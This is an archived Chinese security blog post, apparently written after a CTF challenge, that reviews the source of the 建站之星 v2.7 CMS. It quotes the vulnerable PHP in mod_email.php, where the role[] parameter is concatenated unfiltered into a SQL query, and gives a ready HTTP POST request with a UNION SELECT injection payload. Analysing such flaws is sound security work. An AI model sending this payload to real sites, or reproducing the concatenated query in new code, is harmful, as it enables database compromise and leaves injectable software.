---
title: 建站之星v2.7SQL注入
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/511.html
published_at: '2018-11-24'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- CodeReview
- PHP
- SQLi
summary: CTF比赛中出了这个CMS的题 下载回源码看了下
license: 版权归原作者所有
content_hash: sha256:1e1a79af3a7a93a76d5f6a620d1ab4e2275c0c000d8b7100e2e28c0b2204b315
---

> **原文标题**：建站之星v2.7SQL注入
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/511.html>
> **发布日期**：2018-11-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

CTF比赛中出了这个CMS的题 下载回源码看了下

问题出在`module/mod_email.php`第147行左右

```php
public function do_mail(){
   		global $db;
    	$title = ParamHolder::get("title");
    	$msg = ParamHolder::get("email_s");
    	$msg .= ParamHolder::get("email_m");
    	$roles = ParamHolder::get("role");
    	$type = ParamHolder::get("type");
    	$user_email = ParamHolder::get('users');
    	$send_id = SessionHolder::get("user/id");
    	$time = time();
    	$ok = 0;
    .............省略
    	else{//邮件群发
			foreach ($roles as $k=>$row){
				$sql = "select id,login,email from ".Config::$tbl_prefix."users where s_role='{".$row."}'";
			    $res = $db->query($sql);
			    $emails = $res->fetchRows();
				if (!empty($emails)) {
	    			foreach ($emails as $eml){
				        if($this->send_mail($title,$msg,$eml['email'])){
				        	$ok++;
				        	$sql = "insert into ".Config::$tbl_prefix."emails(`title`,`content`,user_id,user_name,is_mail,send_id,is_read,is_ok,create_time) values('{$title}','{$msg}','{$eml['id']}','{$eml['login']}',1,{$send_id},0,1,'{$time}')";
	    					$db->query($sql);
				        }else{
				        	$sql = "insert into ".Config::$tbl_prefix."emails(`title`,`content`,user_id,user_name,is_mail,send_id,is_read,is_ok,create_time) values('{$title}','{$msg}','{$eml['id']}','{$eml['login']}',1,{$send_id},0,0,'{$time}')";
	    					$db->query($sql);
				        	$s_err[] = $eml['login'];
				        }
	    			}
	    		}else{
```

SQL语句`$sql = "select id,login,email from ".Config::$tbl_prefix."users where s_role='{".$row."}'";`

其中SQL语句中的`$row`为遍历`$roles`后的内容，没有做过滤导致SQL注入

Payload:

```
POST /index.php?_a=do_mail&_m=mod_email HTTP/1.1
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Host: localhost
Connection: close
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/69.0.3497.81 Safari/537.36
Content-Length: 112
title=aa&email_s=a&email_m=a&type=a&users=aaaa'|aaa&role[]=abdc}'+union+select+
1,user(),3#
```
